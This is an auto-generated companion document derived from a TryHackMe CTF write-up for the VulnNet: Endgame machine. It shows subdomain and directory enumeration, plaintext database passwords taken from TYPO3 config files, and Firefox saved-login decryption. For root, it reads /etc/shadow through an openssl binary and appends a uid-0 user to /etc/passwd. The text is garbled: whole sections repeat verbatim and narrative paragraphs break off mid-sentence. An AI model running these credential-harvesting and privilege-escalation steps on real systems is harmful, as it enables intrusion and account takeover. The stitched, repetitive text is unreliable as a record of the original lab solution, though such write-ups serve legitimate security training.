# VulnNet: Endgame

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-35B949560EC97FAC`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/VulnNet-Endgame/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/VulnNet-Endgame/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe VulnNet: Endgame room, there are tons of stuff that's worth learning! Without further ado, let's dive in.

## Concept

Welcome to my another writeup! In this TryHackMe VulnNet: Endgame room, there are tons of stuff that's worth learning! Without further ado, let's dive in.

## Objective

Reproduce the documented solution for VulnNet: Endgame and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Background
- HTTP on Port 80
- HTTP on Port 80 (command 2)
- HTTP on Port 80 (command 3)

## Tools

gobuster, ffuf, dirb, burpsuite, sqlmap, curl, wget, netcat, socat, python, file, john, openssl, git

## Phases

### analysis: Background

Hack your way into this simulated vulnerable infrastructure. No puzzles. Enumeration is the key. Difficulty: Medium Overall difficulty for me: Hard Initial foothold: Hard Privilege escalation: Medium

Documented artifact:
VulnNet series is back with a new challenge.

It's the final challenge in this series, compromise the system. Enumeration is the key.

Deploy the vulnerable machine by clicking the "Start Machine" button. Access the system at http://MACHINE_IP and http://vulnnet.thm domain. Answer the task questions to complete the challenge.

You can contact me here:

- Discord: SkyWaves#1397

I don't reply during working hours.

Icon created by Freepik - Flaticon

### analysis: HTTP on Port 80

http://{target_ip}/: http://vulnnet.thm/: Nothing interesting. Since we have a domain, let's fuzz the subdomain via ffuf: Found subdomains: shop, api and blog. Adding new subdomains to /etc/hosts: http://shop.vulnnet.thm/: The login button is an empty anchor, which is a rabbit hole. http://blog.vulnnet.thm/: In the Author page, we can find a user called SkyWaves, not sure is it useful. Also, in the bottom of this page, it's saying this is a template: http://vulnnet.thm/: By enumerating hidden d

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/VulnNet-Endgame]
└─# curl -vv http://admin1.vulnnet.thm/fileadmin/user_upload/
*   Trying {target_ip}:80...
* Connected to admin1.vulnnet.thm ({target_ip}) port 80 (#0)
> GET /fileadmin/user_upload/ HTTP/1.1
> Host: admin1.vulnnet.thm
> User-Agent: curl/7.85.0
> Accept: */*
> 
* Mark bundle as not supporting multiuse
< HTTP/1.1 200 OK
< Date: Mon, 12 Sep 2022 03:26:46 GMT
< Server: Apache/2.4.29 (Ubuntu)
< Last-Modified: Tue, 14 Jun 2022 17:02:42 GMT
< ETag: "0-5e16b5f699eca"
< Accept-Ranges: bytes
< Content-Length: 0
< Content-Type: text/html
< 
* Connection #0 to host admin1.vulnnet.thm left intact

**Expected:** Our services are accessible only through the vulnnet.thm domain!
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/VulnNet-Endgame]
└─# ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt -u http://vulnnet.thm/ -H "Host: FUZZ.vulnnet.thm" -fw 9 
[...]
shop                    [Status: 200, Size: 26701, Words: 11619, Lines: 525, Duration: 240ms]
api                     [Status: 200, Size: 44, Words: 7, Lines: 1, Duration: 319ms]
blog                    [Status: 200, Size: 19316, Words: 1236, Lines: 391, Duration: 2879ms]
...
{target_ip} vulnnet.thm shop.vulnnet.thm api.vulnnet.thm blog.vulnnet.thm
...
Mediumish Theme by WowThemes.net
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/VulnNet-Endgame]
└─# gobuster dir -u http://vulnnet.thm/ -w /usr/share/wordlists/dirb/common.txt -t 100 -x php,html,txt,bak
[...]
/README.txt           (Status: 200) [Size: 743]
...
TITLE: 
Soon - Responsive Free HTML5 Bootstrap Template

AUTHOR:
DESIGNED & DEVELOPED by FREEHTML5.co
[...]
...
VulnNet API is up!
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/VulnNet-Endgame]
└─# gobuster dir -u http://api.vulnnet.thm/ -w /usr/share/wordlists/dirb/common.txt
[...]
/index.php            (Status: 200) [Size: 18]
...
┌──(roo

### analysis: HTTP on Port 80 (command 2)

http://{target_ip}/: http://vulnnet.thm/: Nothing interesting. Since we have a domain, let's fuzz the subdomain via ffuf: Found subdomains: shop, api and blog. Adding new subdomains to /etc/hosts: http://shop.vulnnet.thm/: The login button is an empty anchor, which is a rabbit hole. http://blog.vulnnet.thm/: In the Author page, we can find a user called SkyWaves, not sure is it useful. Also, in the bottom of this page, it's saying this is a template: http://vulnnet.thm/: By enumerating hidden d

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/VulnNet-Endgame]
└─# curl -vv http://admin1.vulnnet.thm/typo3temp/            
*   Trying {target_ip}:80...
* Connected to admin1.vulnnet.thm ({target_ip}) port 80 (#0)
> GET /typo3temp/ HTTP/1.1
> Host: admin1.vulnnet.thm
> User-Agent: curl/7.85.0
> Accept: */*
> 
* Mark bundle as not supporting multiuse
< HTTP/1.1 200 OK
< Date: Mon, 12 Sep 2022 03:31:08 GMT
< Server: Apache/2.4.29 (Ubuntu)
< Last-Modified: Tue, 14 Jun 2022 17:10:27 GMT
< ETag: "0-5e16b7b277ce4"
< Accept-Ranges: bytes
< Content-Length: 0
< Content-Type: text/html
< 
* Connection #0 to host admin1.vulnnet.thm left intact

**Expected:** Our services are accessible only through the vulnnet.thm domain!
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/VulnNet-Endgame]
└─# ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt -u http://vulnnet.thm/ -H "Host: FUZZ.vulnnet.thm" -fw 9 
[...]
shop                    [Status: 200, Size: 26701, Words: 11619, Lines: 525, Duration: 240ms]
api                     [Status: 200, Size: 44, Words: 7, Lines: 1, Duration: 319ms]
blog                    [Status: 200, Size: 19316, Words: 1236, Lines: 391, Duration: 2879ms]
...
{target_ip} vulnnet.thm shop.vulnnet.thm api.vulnnet.thm blog.vulnnet.thm
...
Mediumish Theme by WowThemes.net
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/VulnNet-Endgame]
└─# gobuster dir -u http://vulnnet.thm/ -w /usr/share/wordlists/dirb/common.txt -t 100 -x php,html,txt,bak
[...]
/README.txt           (Status: 200) [Size: 743]
...
TITLE: 
Soon - Responsive Free HTML5 Bootstrap Template

AUTHOR:
DESIGNED & DEVELOPED by FREEHTML5.co
[...]
...
VulnNet API is up!
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/VulnNet-Endgame]
└─# gobuster dir -u http://api.vulnnet.thm/ -w /usr/share/wordlists/dirb/common.txt
[...]
/index.php            (Status: 200) [Size: 18]
...
┌──(roo

### analysis: HTTP on Port 80 (command 3)

http://{target_ip}/: http://vulnnet.thm/: Nothing interesting. Since we have a domain, let's fuzz the subdomain via ffuf: Found subdomains: shop, api and blog. Adding new subdomains to /etc/hosts: http://shop.vulnnet.thm/: The login button is an empty anchor, which is a rabbit hole. http://blog.vulnnet.thm/: In the Author page, we can find a user called SkyWaves, not sure is it useful. Also, in the bottom of this page, it's saying this is a template: http://vulnnet.thm/: By enumerating hidden d

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/VulnNet-Endgame]
└─# searchsploit typo3   
---------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                    |  Path
---------------------------------------------------------------------------------- ---------------------------------
TYPO3 - Arbitrary File Retrieval                                                  | php/webapps/15856.php
Typo3 - File Disclosure                                                           | php/webapps/17905.txt
Typo3 3.5 b5 - 'showpic.php' File Enumeration                                     | php/webapps/22297.pl
Typo3 3.5 b5 - 'Translations.php' Remote File Inclusion                           | php/webapps/22298.txt
Typo3 3.5 b5 - HTML Hidden Form Field Information Disclosure (1)                  | php/webapps/22315.pl
Typo3 3.5 b5 - HTML Hidden Form Field Information D

**Expected:** Our services are accessible only through the vulnnet.thm domain!
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/VulnNet-Endgame]
└─# ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt -u http://vulnnet.thm/ -H "Host: FUZZ.vulnnet.thm" -fw 9 
[...]
shop                    [Status: 200, Size: 26701, Words: 11619, Lines: 525, Duration: 240ms]
api                     [Status: 200, Size: 44, Words: 7, Lines: 1, Duration: 319ms]
blog                    [Status: 200, Size: 19316, Words: 1236, Lines: 391, Duration: 2879ms]
...
{target_ip} vulnnet.thm shop.vulnnet.thm api.vulnnet.thm blog.vulnnet.thm
...
Mediumish Theme by WowThemes.net
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/VulnNet-Endgame]
└─# gobuster dir -u http://vulnnet.thm/ -w /usr/share/wordlists/dirb/common.txt -t 100 -x php,html,txt,bak
[...]
/README.txt           (Status: 200) [Size: 743]
...
TITLE: 
Soon - Responsive Free HTML5 Bootstrap Template

AUTHOR:
DESIGNED & DEVELOPED by FREEHTML5.co
[...]
...
VulnNet API is up!
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/VulnNet-Endgame]
└─# gobuster dir -u http://api.vulnnet.thm/ -w /usr/share/wordlists/dirb/common.txt
[...]
/index.php            (Status: 200) [Size: 18]
...
┌──(roo

### analysis: www-data to system

Found user system: Found MySQL credentials in /var/www/admin1/typo3conf/LocalConfiguration.php: I tried password reuse for the user system, but no dice. Found another MySQL credentials in /var/www/api/index.php: Again. tried password reuse for use system, but no luck. Found another MySQL credentials again in /var/www/html/typo3-2/typo3conf/LocalConfiguration.php: Again, failed for password reuse. In user system's home directory, there is a .mozilla directory, which holds firefox's history of it'

```php
'dbname' => 'vn_admin',
'driver' => 'mysqli',
'host' => '127.0.0.1',
'password' => 'q2SbGTnSSWB95',
```

**Expected:** www-data@vulnnet-endgame:/tmp$ cat /etc/passwd | grep /bin/bash
root:x:0:0:root:/root:/bin/bash
system:x:1000:1000:system,,,:/home/system:/bin/bash
...
www-data@vulnnet-endgame:/home/system$ ls -lah
[..]
drwxr-xr-x  4 system system 4.0K Jun 14 11:56 .mozilla
...
┌──(root🌸siunam)-[~/…/home/system/.mozilla/firefox]
└─# ls -lah               
total 36K
drwxr-xr-x  7 root root 4.0K Jun 14 13:21  .
drwxr-xr-x  4 root root 4.0K Jun 14 11:56  ..
drwxr-xr-x 13 root root 4.0K Jun 14 10:43  2fjnrwth.default-release
drwxr-xr-x  2 root root 4.0K Jun 14 11:56  2o9vd4oi.default
drwxr-xr-x 13 root root 4.0K Jun 14 13:37  8mk7ix79.default-release
drwxr-xr-x  3 root root 4.0K Jun 14 11:56 'Crash Reports'
-rwxr-xr-x  1 root root   62 Jun 14 11:56  installs.ini
drwxr-xr-x  2 root root 4.0K Jun 14 11:56 'Pending Pings'
-rwxr-xr-x  1 root root  259 Jun 14 11:56  profiles.ini
...
┌──(root🌸siunam)-[~/…/system/.mozilla/firefox/2fjnrwth.default-release]
└─# ls -lah 
[...]
-rwxr-xr-x  1 root root  658 Jun 14 10:43 logins.json
[...]
...
┌──(root🌸siunam)-[/opt]
└─# git clone https://github.com/unode/firefox_decrypt.git
...
www-data@vulnnet-endgame:/tmp$ su system
Password: 
<REDACTED_SECRET> whoami

### analysis: www-data to system (command 2)

Found user system: Found MySQL credentials in /var/www/admin1/typo3conf/LocalConfiguration.php: I tried password reuse for the user system, but no dice. Found another MySQL credentials in /var/www/api/index.php: Again. tried password reuse for use system, but no luck. Found another MySQL credentials again in /var/www/html/typo3-2/typo3conf/LocalConfiguration.php: Again, failed for password reuse. In user system's home directory, there is a .mozilla directory, which holds firefox's history of it'

```php
$servername = "localhost";
$username = "dbadmin";
$password = <REDACTED_SECRET>";
```

**Expected:** www-data@vulnnet-endgame:/tmp$ cat /etc/passwd | grep /bin/bash
root:x:0:0:root:/root:/bin/bash
system:x:1000:1000:system,,,:/home/system:/bin/bash
...
www-data@vulnnet-endgame:/home/system$ ls -lah
[..]
drwxr-xr-x  4 system system 4.0K Jun 14 11:56 .mozilla
...
┌──(root🌸siunam)-[~/…/home/system/.mozilla/firefox]
└─# ls -lah               
total 36K
drwxr-xr-x  7 root root 4.0K Jun 14 13:21  .
drwxr-xr-x  4 root root 4.0K Jun 14 11:56  ..
drwxr-xr-x 13 root root 4.0K Jun 14 10:43  2fjnrwth.default-release
drwxr-xr-x  2 root root 4.0K Jun 14 11:56  2o9vd4oi.default
drwxr-xr-x 13 root root 4.0K Jun 14 13:37  8mk7ix79.default-release
drwxr-xr-x  3 root root 4.0K Jun 14 11:56 'Crash Reports'
-rwxr-xr-x  1 root root   62 Jun 14 11:56  installs.ini
drwxr-xr-x  2 root root 4.0K Jun 14 11:56 'Pending Pings'
-rwxr-xr-x  1 root root  259 Jun 14 11:56  profiles.ini
...
┌──(root🌸siunam)-[~/…/system/.mozilla/firefox/2fjnrwth.default-release]
└─# ls -lah 
[...]
-rwxr-xr-x  1 root root  658 Jun 14 10:43 logins.json
[...]
...
┌──(root🌸siunam)-[/opt]
└─# git clone https://github.com/unode/firefox_decrypt.git
...
www-data@vulnnet-endgame:/tmp$ su system
Password: 
<REDACTED_SECRET> whoami

### analysis: www-data to system (command 3)

Found user system: Found MySQL credentials in /var/www/admin1/typo3conf/LocalConfiguration.php: I tried password reuse for the user system, but no dice. Found another MySQL credentials in /var/www/api/index.php: Again. tried password reuse for use system, but no luck. Found another MySQL credentials again in /var/www/html/typo3-2/typo3conf/LocalConfiguration.php: Again, failed for password reuse. In user system's home directory, there is a .mozilla directory, which holds firefox's history of it'

```php
'dbname' => 'typo33',
'driver' => 'mysqli',
'host' => '127.0.0.1',
'password' => 'SuperSecret321',
```

**Expected:** www-data@vulnnet-endgame:/tmp$ cat /etc/passwd | grep /bin/bash
root:x:0:0:root:/root:/bin/bash
system:x:1000:1000:system,,,:/home/system:/bin/bash
...
www-data@vulnnet-endgame:/home/system$ ls -lah
[..]
drwxr-xr-x  4 system system 4.0K Jun 14 11:56 .mozilla
...
┌──(root🌸siunam)-[~/…/home/system/.mozilla/firefox]
└─# ls -lah               
total 36K
drwxr-xr-x  7 root root 4.0K Jun 14 13:21  .
drwxr-xr-x  4 root root 4.0K Jun 14 11:56  ..
drwxr-xr-x 13 root root 4.0K Jun 14 10:43  2fjnrwth.default-release
drwxr-xr-x  2 root root 4.0K Jun 14 11:56  2o9vd4oi.default
drwxr-xr-x 13 root root 4.0K Jun 14 13:37  8mk7ix79.default-release
drwxr-xr-x  3 root root 4.0K Jun 14 11:56 'Crash Reports'
-rwxr-xr-x  1 root root   62 Jun 14 11:56  installs.ini
drwxr-xr-x  2 root root 4.0K Jun 14 11:56 'Pending Pings'
-rwxr-xr-x  1 root root  259 Jun 14 11:56  profiles.ini
...
┌──(root🌸siunam)-[~/…/system/.mozilla/firefox/2fjnrwth.default-release]
└─# ls -lah 
[...]
-rwxr-xr-x  1 root root  658 Jun 14 10:43 logins.json
[...]
...
┌──(root🌸siunam)-[/opt]
└─# git clone https://github.com/unode/firefox_decrypt.git
...
www-data@vulnnet-endgame:/tmp$ su system
Password: 
<REDACTED_SECRET> whoami

### analysis: system to root

During the enumeration process in www-data, I also found that the /home/system/Utils kinda weird: Let's check that out: In here, we see 3 binaries. According to GTFOBins, openssl could be abused to escalate our privilege to root! Let's test reading /etc/shadow: Wait, we can read /etc/shadow?? Hmm... If we can read /etc/shadow, then we might also can write things to /etc/passwd! To gain root privilege, we can: Generate a password hash for passwd: Copy /etc/passwd, add a new user with root privile

Documented artifact:
system@vulnnet-endgame:~/Utils$ cp /etc/passwd /tmp/passwd.bak

system@vulnnet-endgame:~/Utils$ echo "pwned:\$1\$.YB66nk1\$8Gsn7z0GJMm8eH8D95k0K1:0:0:root:/root:/bin/bash" >> /tmp/passwd.bak

**Expected:** system@vulnnet-endgame:~$ ls -lah
[...]
dr-xr-x---  2 system system 4.0K Jun 14 13:24 Utils
...
system@vulnnet-endgame:~/Utils$ ls -lah
total 1.1M
dr-xr-x---  2 system system 4.0K Jun 14 13:24 .
drwxr-xr-x 18 system system 4.0K Jun 15 17:12 ..
-r-xr-x---  1 system system 707K Jun 14 13:23 openssl
-r-xr-x---  1 system system 175K Jun 14 13:24 unzip
-r-xr-x---  1 system system 212K Jun 14 13:23 zip
...
system@vulnnet-endgame:~/Utils$ ./openssl enc -in /etc/shadow
root:$6$cB/S/D17${Redacted}.uZ38MHH4rQxamADbI/:19157:0:99999:7:::
daemon:*:18885:0:99999:7:::
bin:*:18885:0:99999:7:::
sys:*:18885:0:99999:7:::
sync:*:18885:0:99999:7:::
games:*:18885:0:99999:7:::
man:*:18885:0:99999:7:::
[...]

system@vulnnet-endgame:~/Utils$ ls -lah /etc/shadow
-rw-r----- 1 root shadow 1.5K Jun 14 16:48 /etc/shadow
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Vulnnet-Endgame]
└─# openssl passwd pwnedpassword
$1$.YB66nk1$8Gsn7z0GJMm8eH8D95k0K1
...
system@vulnnet-endgame:~/Utils$ cat /tmp/passwd.bak | ./openssl enc -out /etc/passwd

system@vulnnet-endgame:~/Utils$ cat /etc/passwd
[...]
pwned:$1$.YB66nk1$8Gsn7z0GJMm8eH8D95k0K1:0:0:root:/root:/bin/bash
...
system@vulnnet-endgame:~/Utils$ su pwned
Password: 
<REDACTED_SECRET>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/VulnNet-Endgame/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/VulnNet-Endgame/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
